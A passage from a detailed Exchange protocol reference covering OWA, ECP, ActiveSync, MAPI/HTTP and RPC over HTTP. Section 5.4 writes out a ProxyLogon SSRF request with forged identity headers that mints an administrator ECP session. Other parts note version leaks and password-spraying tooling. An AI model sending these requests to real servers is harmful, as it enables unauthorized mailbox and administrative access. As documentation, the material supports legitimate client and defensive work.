  pinning, so any load balancer is fine.
- NTLM pins you to one backend per TCP connection; a pool of connections = a pool of
  authentications. For volume operations, prefer Basic (if enabled) or Kerberos, or accept the
  per-connection cost.
- `X-AnchorMailbox` matters more with NTLM because the CAS may otherwise route by the
  authenticating account.

### 3.5 Affinity / anchor headers (recap, `[V]`)

```http
POST /EWS/Exchange.asmx HTTP/1.1
Authorization: NTLM <...>
X-AnchorMailbox: target@contoso.com
X-PreferServerAffinity: true
Content-Type: text/xml; charset=utf-8
```

Response then includes `X-BackEndCookie`/`X-BackEndOverrideCookie`; replay it verbatim (with
`X-PreferServerAffinity: true`) for `Subscribe`/`GetEvents`/`GetStreamingEvents`/`Unsubscribe` and
for any impersonated high-volume workload.

---

## 4. OWA

### 4.1 Auth flow

1. `GET https://<host>/owa/` → `302` to
   `/owa/auth/logon.aspx?url=%2fowa%2f&reason=0` (forms-based auth, FBA) — or `401 Negotiate` if
   Windows Integrated is the only method. `[O]`
2. `GET /owa/auth/logon.aspx?...` → HTML form. Hidden fields include `destination`, `flags`,
   `forcedownlevel`, `isUtf8`, and (2016+) a `canary`/`X-OWA-CANARY` bootstrap. `[O]`
3. `POST /owa/auth.owa` — **the actual credential endpoint** (not `logon.aspx`) `[S]`:

```http
POST /owa/auth.owa HTTP/1.1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 ...

destination=https%3A%2F%2Fmail.contoso.com%2Fowa%2F&flags=4&forcedownlevel=0&username=CONTOSO%5Cuser&password=<password>&passwordText=&isUtf8=1
```

Documented-by-observation parameter set `[S]` (MailSniper `Invoke-PasswordSprayOWA`,
`Invoke-UsernameHarvestOWA`, `Get-BaseLineResponseTime`; owaManage `ListFolder`):

| Param | Value | Notes |
|---|---|---|
| `destination` | absolute URL, e.g. `https://mail.contoso.com/owa/` or `/owa/` | post-auth redirect target |
| `flags` | `4` (also seen `0`, `1`) | bitmask; `4` is what OWA/2013+ and every tool sends. Exact bit meanings undocumented `[?]` |
| `forcedownlevel` | `0` | `1` would force the light/basic client |
| `username` | `DOMAIN\user` or `user@domain` or `user` | `DOMAIN\user` is what MailSniper uses |
| `password` | cleartext | |
| `passwordText` | empty | present in OWA's own form; usually empty `[O]` |
| `isUtf8` | `1` | |
| `trusted` | `0`/`1` | "This is a private computer" (persistent cookie). `[?]` |
| `isc` | `1` | appears in some OWA 2013+ logon URLs; semantics undocumented. Pass through if present in the target's form, otherwise omit. `[?]` |
| `reason` | `0` (clean), `2` (bad credentials), `6`? | query param on the redirect back to `logon.aspx`, not a POST field `[O]` |

4. Success → `302` to `destination`, `Set-Cookie: cadata=...; X-OWA-CANARY=...; ASP.NET_SessionId=...`.
   Failure → `302` back to `logon.aspx?reason=2` (also `&url=...`). `[O]`
5. Subsequent requests send the cookies; OWA also requires `X-OWA-CANARY` (header or query) for
   state-changing `/owa/service.svc` calls. `[S]`

### 4.2 Cookies

| Cookie | Set by | Purpose |
|---|---|---|
| `cadata` | `/owa/auth.owa` (and `/ecp/`) | Encrypted FBA logon ticket — the actual session credential for OWA/ECP. `[O]` |
| `ASP.NET_SessionId` | IIS/ASP.NET | Server-side session id; set on `/owa/`, `/ecp/`. `[V]` |
| `X-OWA-CANARY` | OWA | Anti-CSRF canary; mirrored into the `X-OWA-CANARY` request header (or `?X-OWA-CANARY=` query) for `/owa/service.svc`. Presence of this cookie after a `POST /owa/auth.owa` is the canonical "login succeeded" test `[S]` |
| `mkt` | OWA | Market/locale (`en-US`) — used for UI language, not auth. `[O]` |
| `RpsContextCookie` | OWA/ECP after auth | RPS (Remote PowerShell) context; carries the serialized `RPSContext` used to reach the Exchange PowerShell backend without re-auth. `[O]` |
| `msExchEcpCanary` | ECP | ECP's own CSRF canary cookie (distinct from `X-OWA-CANARY`). `[S]` |
| `DefaultAnchorMailbox` | OWA | Cached anchor mailbox for routing. `[O]` |
| `outlook_samesite`, `ClientId`, `OWA_USER_CONTEXT`? | OWA | UI/telemetry. `[?]` |

### 4.3 `/owa/service.svc` — the OWA JSON service

`[S]` owaManage.py (working client) and OWA's own JS conventions:

```http
POST /owa/service.svc?action=FindItem HTTP/1.1
Content-Type: application/json; charset=utf-8
Action: FindItem
X-OWA-CANARY: <value of the X-OWA-CANARY cookie>
Cookie: cadata=...; X-OWA-CANARY=...; ASP.NET_SessionId=...
```

```json
{"__type":"FindItemJsonRequest:#Exchange",
 "Header":{"__type":"JsonRequestHeaders:#Exchange",
           "RequestServerVersion":"Exchange2013",
           "TimeZoneContext":{"__type":"TimeZoneContext:#Exchange",
             "TimeZoneDefinition":{"__type":"TimeZoneDefinitionType:#Exchange","Id":"SA Pacific Standard Time"}}},
 "Body":{"__type":"FindItemRequest:#Exchange",
   "ItemShape":{"__type":"ItemResponseShape:#Exchange","BaseShape":"IdOnly"},
   "ParentFolderIds":[{"__type":"DistinguishedFolderId:#Exchange","Id":"inbox"}],
   "Traversal":"Shallow",
   "Paging":{"__type":"IndexedPageView:#Exchange","BasePoint":"Beginning","Offset":0,"MaxEntriesReturned":100},
   "ViewFilter":"All","ClutterFilter":"All","IsWarmUpSearch":0,"ShapeName":"MailListItem",
   "SortOrder":[{"__type":"SortResults:#Exchange","Order":"Descending",
                 "Path":{"__type":"PropertyUri:#Exchange","FieldURI":"DateTimeReceived"}}]}}
```

Essentials:
- Both `?action=<Name>` **and** an `Action: <Name>` header are sent. `[S]`
- Every object needs a `__type` discriminator of the form `<Type>:#Exchange`; request wrapper is
  `<Name>JsonRequest`; response wrapper is `<Name>JsonResponse`. `[S]`
- `ShapeName` is an OWA-only hint (`MailListItem`, `ItemPart`, `ConversationListItem`, …) that selects
  a server-side projection — it is how OWA returns rich list data in one round trip. `[O]`
- Attachment download uses a different route family with an `/s/` (session) segment:

```http
GET /owa/service.svc/s/GetFileAttachment?id=<AttachmentIdUrlEncoded>&X-OWA-CANARY=<canary> HTTP/1.1
```

  Other known `/s/` methods: `GetItem`, `GetAttachmentThumbnail`, `CreateAttachmentFromLocalFile`,
  `GetOwaUserConfiguration`, `UpdateItem`, `CreateItem`, `DeleteItem`, `MoveItem`, `CopyItem`,
  `SendItem`, `GetPersona`, `FindPeople`, `GetCalendarView`, `GetUserPhoto`. `[O]`
- `X-OWA-Version` is **required** on some `/owa/service.svc` calls (OWA JS always sends it); value
  looks like `15.1.2507.6`. Omitting it yields 400/`InvalidRequest` on 2016+. `[?]`

### 4.4 Version detection from OWA

- `GET /owa/` → response header **`X-OWA-Version: 15.1.2507.6`** `[V]`/`[O]` (Microsoft Q&A thread
  "Exposed X-OWA-Version HTTP Header reveals Exchange server Build number"; the NSE script
  `ms-exchange-version.nse` uses exactly this as method 1).
- Fallback: parse the body of `GET /owa` (no trailing slash) for a versioned static path — regex
  `/owa/auth/(\d+\.\d+\.\d+)` or `/owa/(\d+\.\d+\.\d+)` `[S]` (NSE). Real OWA HTML references assets
  as `/owa/15.1.2507/scripts/...` and `/owa/auth/15.1.2507/...`; both patterns occur by CU.
- `/owa/auth/x.js` — a static OWA helper script that exists on 2013+ and 404s on 2010; useful as a
  cheap "is this OWA 2013+" probe and, on some CUs, its content/`Referer`-path exposes the build
  directory. `[?]` Do not rely on it for an exact build when `X-OWA-Version` is present.
- `GET /owa/auth/logon.aspx` returns the logon page including versioned asset URLs and the
  `X-OWA-Version` header on 2016+. `[O]`

---

## 5. ECP — Exchange Control Panel

### 5.1 Endpoints

| Path | Purpose |
|---|---|
| `/ecp/` | ECP SPA shell; unauthenticated → `302 /owa/auth/logon.aspx?url=%2fecp%2f...` `[O]` |
| `/ecp/?ExchClientVer=15.1` | version-pinned shell (OWA passes this) `[O]` |
| `/ecp/DDI/DDIService.svc/<Method>?schema=<Schema>` | **primary DDI JSON API** (see 5.2) |
| `/ecp/DDI/DDI.asmx` | legacy SOAP DDI endpoint; still present on 2013/2016 `[?]` |
| `/ecp/proxyLogon.ecp` | internal session-mint used front-end→back-end (see 5.4) |
| `/ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application` | ClickOnce manifest → exact build `[S]` |
| `/ecp/<build>/exporttool/...` | version-pinned manifest `[S]` |
| `/ecp/about.aspx` | diagnostics page; leaks RBAC role list when authenticated `[S]` |
| `/ecp/auth/...` | not a documented sub-tree; ECP has **no** own logon page — authentication is OWA's `/owa/auth/*` `[?]` |

### 5.2 DDI request format (JSON, `DDIService.svc`)

`[S]` hausec ProxyLogon PoC, Metasploit `exchange_proxylogon_rce.rb`, `[O]` Orange Tsai ProxyLogon.

```http
POST /ecp/DDI/DDIService.svc/SetObject?schema=OABVirtualDirectory&msExchEcpCanary=<canary>&a=~<random> HTTP/1.1
Content-Type: application/json; charset=utf-8
Cookie: ASP.NET_SessionId=<sid>; msExchEcpCanary=<canary>
```

```json
{"identity":{"__type":"Identity:ECP","DisplayName":"OAB (Default Web Site)","RawIdentity":"<id>"},
 "properties":{"Parameters":{"__type":"JsonDictionaryOfanyType:#Microsoft.Exchange.Management.ControlPanel",
                             "ExternalUrl":"https://x/"}}}
```

- Methods seen in the wild: `GetObject`, `SetObject`, `GetList`, `NewObject`, `RemoveObject`,
  `Invoke`, `GetProgress` `[O]`.
- `schema=` selects the XAML-defined PowerShell pipeline: `OABVirtualDirectory`,
  `ResetOABVirtualDirectory`, `VirtualDirectory`, `Server`, `Mailbox`, `AcceptedDomain`,
  `ActiveSyncDevice`, … `[S]`
- `a=~<int>` is a cache-buster; `msExchEcpCanary` must match the cookie (double-submit) `[S]`.
- Type discriminators are .NET assembly-qualified: `Identity:ECP`,
  `JsonDictionaryOfanyType:#Microsoft.Exchange.Management.ControlPanel` `[S]`.
- `GetObject` response includes `"RawIdentity":"..."` which you feed back into `SetObject` `[S]`.

### 5.3 DDI request format (legacy XML `DDI.asmx`) `[?]`

ECP's older/alternate cmdlet proxy serialises a PowerShell pipeline as an XML document rooted at
`<request>` whose children are cmdlet elements carrying an `IsOfType` type hint, e.g.:

```xml
<?xml version="1.0" encoding="utf-8"?>
<request>
  <Set-OabVirtualDirectory IsOfType="System.Management.Automation.PSCustomObject">
    <Identity IsOfType="System.String">OAB (Default Web Site)</Identity>
    <ExternalUrl IsOfType="System.String">https://x/</ExternalUrl>
    <Force IsOfType="System.Boolean">true</Force>
  </Set-OabVirtualDirectory>
</request>
```

Marked `[?]`: the element/attribute spelling (`IsOfType` values are .NET type names: `System.String`,
`System.Boolean`, `System.Int32`, `System.Management.Automation.PSCustomObject`,
`System.Management.Automation.SwitchParameter`) is consistent with ECP's PowerShell serializer, but
I could not verify the exact wrapper/`SOAPAction` from a primary source. **Prefer the JSON
`DDIService.svc` interface** (5.2) — it is confirmed working and is what all public ProxyLogon
implementations use. If you must use `DDI.asmx`, capture it from the target's ECP JS bundle first.

### 5.4 `/ecp/proxyLogon.ecp` and the header-trust boundary

`[S]` hausec PoC + `[O]` Orange Tsai: the front end fails to strip ECP's identity headers, so a
request proxied to `:444` with forged headers mints an ECP session as an arbitrary user:

```http
POST /ecp/<junk>.aspx HTTP/1.1
Cookie: X-BEResource=Administrator@<FQDN>:444/ecp/proxyLogon.ecp?a=~<n>;
msExchLogonAccount: S-1-5-21-...-500
msExchLogonMailbox: S-1-5-21-...-500
msExchTargetMailbox: S-1-5-21-...-500
Content-Type: text/xml

<r at="Negotiate" ln="john"><s>S-1-5-21-...</s><s a="7" t="1">S-1-1-0</s><s a="7" t="1">S-1-5-2</s><s a="7" t="1">S-1-5-11</s><s a="7" t="1">S-1-5-15</s><s a="3221225479" t="1">S-1-5-5-0-6948923</s></r>
```

Success signature: `HTTP 241` (non-standard status used by Exchange for this endpoint) plus
`Set-Cookie: ASP.NET_SessionId=...` and `Set-Cookie: msExchEcpCanary=...` `[S]`.

Header roles `[O]`:
- `msExchLogonAccount` — SID the request should be treated as (logon identity)
- `msExchLogonMailbox` — SID whose mailbox context is used
- `msExchTargetMailbox` — SID the operation targets
- `X-BEResource` (cookie) — front-end SSRF override: `<user>@<backend>:444/<path>?a=~<id>`; the CAS
  trusts it and builds the backend URL from it. `X-AnonResource-Backend` is the anonymous-resource
  analogue.

Related ECP surface: `/ecp/DDI/DDIService.svc/GetList?reqId=<ms>&schema=VirtualDirectory` returns the
vdir inventory (perfect recon once authenticated) `[S]`.

### 5.5 ECP cookies summary

`ASP.NET_SessionId` + `msExchEcpCanary` (auth + CSRF, `[S]`), `cadata` (inherited from OWA logon,
`[O]`), `mkt` (locale, `[O]`), `RpsContextCookie` (PowerShell backend context, `[O]`).
ECP reuses the OWA logon *page* but mints its **own** `ASP.NET_SessionId` for `/ecp/`.

---

## 6. ActiveSync (`/Microsoft-Server-ActiveSync`)

### 6.1 Transport and headers

`[V]` MS-ASHTTP §2.2.1/§2.2.4. UTF-8. `POST` for commands, `OPTIONS` for capability discovery,
`Content-Type: application/vnd.ms-sync.wbxml` for WBXML bodies.

```
POST /Microsoft-Server-ActiveSync?Cmd=Sync&User=rmjones&DeviceId=v140Device&DeviceType=SmartPhone HTTP/1.1
Content-Type: application/vnd.ms-sync.wbxml
MS-ASProtocolVersion: 14.0
X-MS-PolicyKey: 0
User-Agent: ASOM
Accept-Language: en-us
Authorization: Basic ZmFrZXVzZXI6eCRwSUFLOUBwOSE=
Content-Length: 868
```

Query parameters (plain form) `[V]` §2.2.1.1.1.2: `Cmd`, `User`, `DeviceId`, `DeviceType`, plus
command-specific ones (`CollectionId`, `ItemId`, `AttachmentName`, `LongId`, `Occurrence`,
`SaveInSent`). The base64 form (`?jAAJBAp2...`) packs the same parameters plus selected headers into a
binary blob; not supported by protocol 2.5/12.0 `[V]`.

Headers `[V]` §2.2.1.1.2:

| Header | Req | Notes |
|---|---|---|
| `Authorization` | yes (Basic/OAuth) | `Basic base64(user:pass)` or `Bearer <token>` |
| `MS-ASProtocolVersion` | yes if plain-text query | e.g. `14.0`, `16.1` |
| `Content-Type` | per command | `application/vnd.ms-sync.wbxml`; `message/rfc822` for `SendMail` with MIME |
| `X-MS-PolicyKey` | per command | `0` before provisioning; server-assigned afterwards |
| `MS-ASAcceptMultiPart` | no | request multipart responses |
| `Cookie` | no | `Set-Cookie` replay |
| `User-Agent` | no | device profile string |

Auth `[V]` §2.2.1.1.2.2: HTTP Basic is explicitly the documented scheme (plus OAuth and client
certificates). **Basic works even when EWS/OWA only allow Integrated auth**, because the EAS vdir has
its own auth config — this is why EAS is a favourite for password spraying (`MailSniper
Invoke-PasswordSprayEAS`).

### 6.2 OPTIONS

`[V]` MS-ASHTTP §2.2.4 / §4.3:

```
OPTIONS /Microsoft-Server-ActiveSync HTTP/1.1
Host: contoso.com

HTTP/1.1 200 OK
Allow: OPTIONS,POST
MS-Server-ActiveSync: 14.00.0536.000
MS-ASProtocolVersions: 2.0,2.1,2.5,12.0,12.1,14.0
MS-ASProtocolCommands: Sync,SendMail,SmartForward,SmartReply,GetAttachment,GetHierarchy,
 CreateCollection,DeleteCollection,MoveCollection,FolderSync,FolderCreate,FolderDelete,
 FolderUpdate,MoveItems,GetItemEstimate,MeetingResponse,Search,Settings,Ping,ItemOperations,
 Provision,ResolveRecipients,ValidateCert
```

`MS-Server-ActiveSync` is a **version leak** (`15.1.2507.6` on real servers) `[V]`/`[O]`.
`OPTIONS` needs no auth on most deployments `[O]`.

### 6.3 Commands you actually need

| Command | Purpose | Key WBXML body |
|---|---|---|
| `Provision` | negotiate device policy, get `PolicyKey`; also triggers `RemoteWipe` | `Provision/Policies/Policy/PolicyType`, `PolicyKey`, `Status`, `RemoteWipe` |
| `FolderSync` | enumerate folder hierarchy + per-folder `SyncKey` | `FolderSync/SyncKey` (`0` = initial) |
| `Sync` | item-level sync (mail/calendar/contacts) | `Sync/Collections/Collection/CollectionId,SyncKey,GetChanges,WindowSize` + `Options` |
| `GetItemEstimate` | count pending changes without fetching | `GetItemEstimate/Collections/Collection/CollectionId,SyncKey` |
| `Search` | mailbox / GAL / document-library search | `Search/Store`(`Mailbox`\|`GAL`\|`DocumentLibrary`), `Query`, `Options` |
| `ItemOperations` | fetch attachment/body by `FileReference`, `EmptyFolderContents`, `Move` | `ItemOperations/Fetch/Store,FileReference,CollectionId,ItemId` |
| `GetAttachment` | legacy attachment fetch (`AttachmentName` in query) | — |
| `Ping` | long-poll for changes | `Ping/HeartbeatInterval,Folders` |
| `MeetingResponse` | accept/tentative/decline | `MeetingResponse/Request/UserResponse,CollectionId,RequestId` |
| `SendMail` | send (MIME body, `SaveInSent=T/F`) | — |
| `MoveItems` | move between folders | `MoveItems/Move/SrcMsgId,SrcFldId,DstFldId` |
| `Settings` | OOF, device info, user information | `Settings/Oof`, `DeviceInformation`, `UserInformation` |
| `ResolveRecipients` | resolve + optionally fetch certs/availability | `ResolveRecipients/To` |
| `ValidateCert` | S/MIME cert validation | — |

### 6.4 WBXML encoding basics

`[V]` MS-ASWBXML. Header is always:

```
03 01 6A 00
│  │  │  └─ string table length = 0
│  │  └──── charset = 0x6A (UTF-8)
│  └─────── public identifier = 0x01 (unknown)
└────────── WBXML version 1.3
```

Then a stream of tokens:
- Tag with content: `token | 0x40`; tag without content: bare `token`.
- `<Tag/>` (empty) = `token|0x40` immediately followed by `01` (END).
- `01` = END (close current element).
- `00 <page>` = SWITCH_PAGE (change codepage for subsequent tags).
- `03 <utf8 bytes> 00` = STR_I (inline null-terminated string).
- `C3 <len> <bytes>` = OPAQUE.

Worked example `[V]` (MS-ASWBXML §4): `<Sync><Collections><Collection><Class>contacts</Class>…`
→ `45 5C 4F 50 03 43 6F 6E 74 61 63 74 73 00 01 4B 03 32 00 01 …`
(`45` = Sync 0x05|0x40, `5C` = Collections 0x1C|0x40, `4F` = Collection 0x0F|0x40, `50` = Class 0x10|0x40).

Codepages `[V]` §2.1.2.1 (page number → namespace):

```
0 AirSync            1 Contacts          2 Email              3 AirNotify
4 Calendar           5 Move              6 GetItemEstimate    7 FolderHierarchy
8 MeetingResponse    9 Tasks            10 ResolveRecipients 11 ValidateCert
12 Contacts2        13 Ping             14 Provision         15 Search
16 GAL              17 AirSyncBase      18 Settings          19 DocumentLibrary
20 ItemOperations   21 ComposeMail      22 Email2            23 Notes
24 RightsManagement 25 Find
```

Frequently needed tokens:

*AirSync (page 0)* `[V]`: `Sync 05`, `Responses 06`, `Add 07`, `Change 08`, `Delete 09`, `Fetch 0A`,
`SyncKey 0B`, `ClientId 0C`, `ServerId 0D`, `Status 0E`, `Collection 0F`, `Class 10`, `CollectionId 12`,
`GetChanges 13`, `MoreAvailable 14`, `WindowSize 15`, `Commands 16`, `Options 17`, `FilterType 18`,
`Conflict 1B`, `Collections 1C`, `ApplicationData 1D`, `DeletesAsMoves 1E`, `MIMESupport 22`,
`MIMETruncation 23`, `Wait 24`, `Limit 25`, `Partial 26`.

*FolderHierarchy (page 7)* `[V]`: `Folders 05`, `Folder 06`, `DisplayName 07`, `ServerId 08`,
`ParentId 09`, `Type 0A`, `Status 0C`, `Changes 0E`, `Add 0F`, `Delete 10`, `Update 11`,
`SyncKey 12`, `FolderCreate 13`, `FolderDelete 14`, `FolderUpdate 15`, `FolderSync 16`, `Count 17`.

*Provision (page 14)* `[V]`: `Provision 05`, `Policies 06`, `Policy 07`, `PolicyType 08`,
`PolicyKey 09`, `Data 0A`, `Status 0B`, `RemoteWipe 0C`, `EASProvisionDoc 0D`,
`DevicePasswordEnabled 0E`, `AlphanumericDevicePasswordRequired 0F`, … `AllowSimpleDevicePassword 18`,
`MinDevicePasswordComplexCharacters 20`, `AllowWiFi 21`, `AllowTextMessaging 22`.

`Status` values you must handle: `1` success, `2` protocol error, `3` server error, `4` bad
parameters, `5` out-of-space, `6` invalid `SyncKey`, `7` policy failure, `8` auth failure `[V]`
(MS-ASCMD; values are per-command but this set is stable).

Python: PEAS ships a working pure-Python WBXML codec (`peas/peas/dewbxml.py`) plus per-command
builders under `peas/peas/pyActiveSync/client/` `[S]` — good reference or dependency.

### 6.5 Provision flow (device partnership)

`[V]` MS-ASPROV / MS-ASCMD:

1. `POST ?Cmd=Provision` with body `<Provision><Policies><Policy><PolicyType>MS-EAS-Provisioning-WBXML</PolicyType></Policy></Policies></Provision>`
   (page 14 tokens: `Provision 05`, `Policies 06`, `Policy 07`, `PolicyType 08`).
2. Server replies `<Provision><Status>1</Status><Policies><Policy><PolicyType>…</PolicyType>
   <PolicyKey>0</PolicyKey><Data><EASProvisionDoc>…</EASProvisionDoc></Data></Policy></Policies></Provision>`.
3. Client acknowledges with `<Provision><Policies><Policy><PolicyType>…</PolicyType>
   <PolicyKey>0</PolicyKey><Status>1</Status></Policy></Policies></Provision>`.
4. Server returns a real `<PolicyKey>N</PolicyKey>`; every later command sends `X-MS-PolicyKey: N`.
5. `Status` values: `1` success, `2` policy not applied, `3` unknown policy type, `4` policy data
   corrupt, `5` policy key mismatch, `6` device not provisioned, `7` device blocked, `8` … `[V]`.
6. Remote wipe: server → `<Provision><RemoteWipe><Status>1</Status></RemoteWipe></Provision>`;
   client acks with `<RemoteWipe><Status>1</Status></RemoteWipe>`.

**The partnership object itself** (the thing admins list/remove) is created server-side when
provisioning completes and the first `FolderSync`/`Sync` arrives. It is an Exchange mailbox/
`ActiveSyncDevice` object, addressable only from PowerShell, not from the EAS protocol `[V]`:

```powershell
Get-ActiveSyncDevice -Mailbox user@contoso.com | Format-List Identity,DeviceType,DeviceModel,DeviceID,DeviceAccessState,LastSuccessSync
Get-ActiveSyncDeviceStatistics -Mailbox user@contoso.com
Remove-ActiveSyncDevice -Identity "Contoso\user\ExchangeActiveSyncDevices\iPhone§APPLDDFDFDFDF"
Get-ActiveSyncDevice -Filter {DeviceType -eq "iPhone"} | Remove-ActiveSyncDevice
Clear-ActiveSyncDevice -Identity <id>          # cancel a pending remote wipe
```

Over the wire the only "remove" primitive is the server-initiated remote wipe; there is **no**
EAS command that deletes a partnership `[V]`. (A partnership can also be blocked by
`DeviceAccessState`/quarantine rules — `Set-ActiveSyncDeviceAccessRule`, `DeviceAccessState=Blocked`.)

### 6.6 Practical detection/validation

```
OPTIONS /Microsoft-Server-ActiveSync            -> 200 + MS-ASProtocolVersions / MS-Server-ActiveSync
POST  ?Cmd=FolderSync  (body: FolderSync SyncKey 0)  -> 200 WBXML, FolderSync/Status 1
POST  ?Cmd=Provision   (no PolicyKey)          -> 200 WBXML, Policies
```

A `451`/`HTTP 449` (Retry-After) means "provisioning required" `[O]`. `401` with
`WWW-Authenticate: Basic realm="Microsoft-Server-ActiveSync"` confirms Basic is enabled `[O]`.

---

## 7. MAPI/HTTP

### 7.1 Endpoints and transport

`[V]` MS-OXCMAPIHTTP §2.1: **HTTPS only, POST only**, `Content-Type: application/mapi-http`.
Endpoints come from Autodiscover (`Protocol Type="mapiHttp"` → `MailStore/InternalUrl|ExternalUrl`,
`AddressBook/InternalUrl|ExternalUrl`), with the well-known on-prem paths `[O]`:

```
https://<host>/mapi/emsmdb/?MailboxId=<guid>@<domain>     # mailbox (EMSMDB) endpoint
https://<host>/mapi/nspi/?MailboxId=<guid>@<domain>       # address book (NSPI) endpoint
```

The `MailboxId` query value is the mailbox GUID, not the SMTP address. Both accept only `POST`;
`GET` returns 405 `[O]`.

### 7.2 Request/response headers

`[V]` MS-OXCMAPIHTTP §2.2.2, §2.2.3.3, §4.1:

Request:

| Header | Value |
|---|---|
| `Content-Type` | `application/mapi-http` |
| `X-RequestType` | `Connect` \| `Execute` \| `Disconnect` \| `NotificationWait` \| `PING` (mailbox endpoint); `Bind` \| `Unbind` \| `CompareMIds` \| `DNToMId` \| `GetMatches` \| `GetPropList` \| `GetProps` \| `GetSpecialTable` \| `GetTemplateInfo` \| `ModLinkAtt` \| `QueryRows` \| `ResolveNames` \| `ResetTable` \| `SeekEntries` \| `SortTable` \| `UpdateStat` (address book endpoint) |
| `X-ClientInfo` | `{GUID}:<integer>` — GUID must be globally unique per client instance, e.g. `{CDF7F2AC-...-CDF7F2AC3AA0}:123` |
| `X-RequestId` | `<int>:<int>` request sequence, echoed back |
| `X-ClientApplication` | free-form version string, e.g. `Microsoft Outlook 16.0.4266` |
| `Cookie` | all session-context + sequence cookies from previous responses |
| `X-RequestFlags` | **not defined in MS-OXCMAPIHTTP** — no primary source found. Treat as `[?]`; if a target expects it, capture from a real Outlook trace. |

Response:

| Header | Meaning |
|---|---|
| `X-RequestType` | echoed |
| `X-RequestId` | echoed |
| `X-ResponseCode` | `0` = transport success; nonzero = failure. Values: `1` … `5` Invalid Request Type, `6` … `10` mailbox-moved/redirect, … `[V]` table in §2.2.3.3.3 |
| `X-ClientInfo` | echoed |
| `X-ServerApplication` | server version string — **version leak** `[V]` |
| `X-ExpirationInfo` | session-context expiration, ms |
| `X-PendingPeriod` | long-poll hint, ms |
| `Set-Cookie` | session-context cookie + request-sequence cookie |
| `Content-Type` | `application/mapi-http` on `X-ResponseCode: 0` |

In real Outlook traffic the cookies are named `MapiContext`, `MapiSequence`, `MapiData` `[O]`.

Response body framing `[V]` §4.1 — the body is **not** pure binary; it is meta-tags then the payload:

```
PROCESSING\r\n
DONE\r\n
X-ResponseCode: 0\r\n
X-ElapsedTime: <ms>\r\n
X-StartTime: <date/time>\r\n
\r\n
<RESPONSE BODY>
```

### 7.3 Connect handshake

`[V]` MS-OXCMAPIHTTP §2.2.4.1.1 / §4.1. Request body (little-endian):

```
UserDn            : null-terminated ASCII (legacyExchangeDN of the mailbox user)
Flags             : uint32   (MS-OXCRPC Connect ulFlags — Outlook sends 0x00000000;
                              0x00000001 "private", 0x00000002 "under cover",
                              0x00000004 "external" per [MS-OXCRPC] 2.2.x)  [?]
DefaultCodePage   : uint32   (e.g. 1252 = 0x4E4; 65001 = 0x1F601 for UTF-8)
LcidSort          : uint32   (e.g. 0x0409 en-US)
LcidString        : uint32   (e.g. 0x0409)
AuxiliaryBufferSize : uint32
AuxiliaryBuffer   : bytes[AuxiliaryBufferSize]
```

Response body on success `[V]` §2.2.4.1.2: status/error codes plus the connect acknowledgement and,
in the headers, the two `Set-Cookie` values that identify the new session context. A minimal Python
Connect probe:

```python
import struct, uuid, requests
from requests_ntlm import HttpNtlmAuth

user_dn = b"/o=Contoso/ou=Exchange Administrative Group (FYDIBOHF23SPDLT)/cn=Recipients/cn=abc\x00"
body = user_dn + struct.pack("<IIIII", 0, 1252, 0x0409, 0x0409, 0)

h = {
    "Content-Type": "application/mapi-http",
    "X-RequestType": "Connect",
    "X-ClientInfo": "{%s}:1" % str(uuid.uuid4()).upper(),
    "X-RequestId": "1:1",
    "X-ClientApplication": "Outlook/15.0.0",
}
r = requests.post("https://mail.contoso.com/mapi/emsmdb/?MailboxId=%s" % mailbox_guid,
                  data=body, headers=h,
                  auth=HttpNtlmAuth(r"CONTOSO\user", "pass"), verify=False)
print(r.status_code, r.headers.get("X-ResponseCode"), r.headers.get("X-ServerApplication"))
print(r.headers.get("Set-Cookie"))
```

**Detection/validation without a full stack:** a `Connect` attempt that returns
`X-ResponseCode: 0` plus `Set-Cookie: MapiContext=…` proves the endpoint is MAPI/HTTP and your
credentials work. `401` before the body is parsed → auth; `200` with `X-ResponseCode != 0` → auth OK
but request malformed (usually a bad `UserDn`). Also note ProxyShell used a `Connect` to
`/mapi/emsmdb` with a *forged* request to extract the mailbox SID from the response body `[S]`
(`exchange_proxyshell_rce.rb`: `POST /mapi/emsmdb`, `ctype: application/mapi-http`, `X-RequestId`,
then regex `S-\d+-\d+-\d+...` out of the body).

Implementing `Execute` requires ROP payloads (`[MS-OXCROPS]`) — that is the `RopConnect`,
`RopOpenFolder`, `RopGetPropertiesSpecific`, … stack. Doable, but out of scope here; the practical
Python route for mailbox data is EWS.

### 7.4 `X-Elc-*` and other stray headers

No `X-Elc-Ews` (or any `X-Elc-*`) header appears in MS-OXCMAPIHTTP, MS-OXCRPC, MS-OXWS*, or
MS-ASHTTP. `[?]` — probably a misremembered internal/telemetry header. The MAPI/HTTP header set you
can rely on is exactly the §7.2 table.

---

## 8. RPC over HTTP (Outlook Anywhere)

### 8.1 Endpoint

```
https://<host>/rpc/rpcproxy.dll?<targetFQDN>:6001      # mailbox / EMSMDB
https://<host>/rpc/rpcproxy.dll?<targetFQDN>:6004      # directory / NSPI
```

- `rpcproxy.dll` is the Windows **RPC over HTTP Proxy** ISAPI, not Exchange code. `[V]`
- `6001` = RPC/HTTP endpoint for the Exchange store (EMSMDB); `6004` = the directory (NSPI). The
  query value is the *backend* server the proxy must reach, i.e. an SSRF-shaped surface by design. `[O]`
- The virtual directory `/rpc` is created by `Set-OutlookAnywhere` (Exchange 2013+:
  `Set-OutlookAnywhere -ExternalHostname ... -SSLOffloading ...`); authentication is configured
  separately from EWS and is NTLM/Negotiate by default (`-IISAuthenticationMethods Ntlm,Negotiate`).
- Supported only over HTTPS in any modern deployment; plain HTTP `/rpc` is removed.

### 8.2 Protocol behaviour `[V]` MS-RPCH

- The client first issues an `RPC_IN_DATA` request carrying the RPC/HTTP `CONNECT`-equivalent
  handshake (`RPC_OUT_DATA` for the server→client direction). These are **non-standard HTTP methods**
  and must be sent as such — `requests` allows them, but some proxies/WAFs drop unknown methods.
- For the lifetime of the virtual connection both channels stay open: `RPC_IN_DATA` is a long-lived
  POST (client → server), `RPC_OUT_DATA` is a long-lived response stream (server → client).
- Required headers on the first `RPC_IN_DATA`: `Content-Length`, `Content-Type: application/rpc`,
  `User-Agent: MSRPC`, `Accept: application/rpc`, `Connection: Keep-Alive`, `Authorization: NTLM …`.
- After the 401/NTLM negotiation, the RPC/HTTP channel enforces **NTLM session security**: every
  PDU after the handshake is signed and sealed with the session key derived during authentication.
  That is why `requests_ntlm`'s `session_security.wrap()/unwrap()` exists (`[S]`, see §3.2 item 8).
- Then normal MS-RPC takes over: bind to the `EMSMDB`/`NSPI` interface UUIDs (via the endpoint mapper
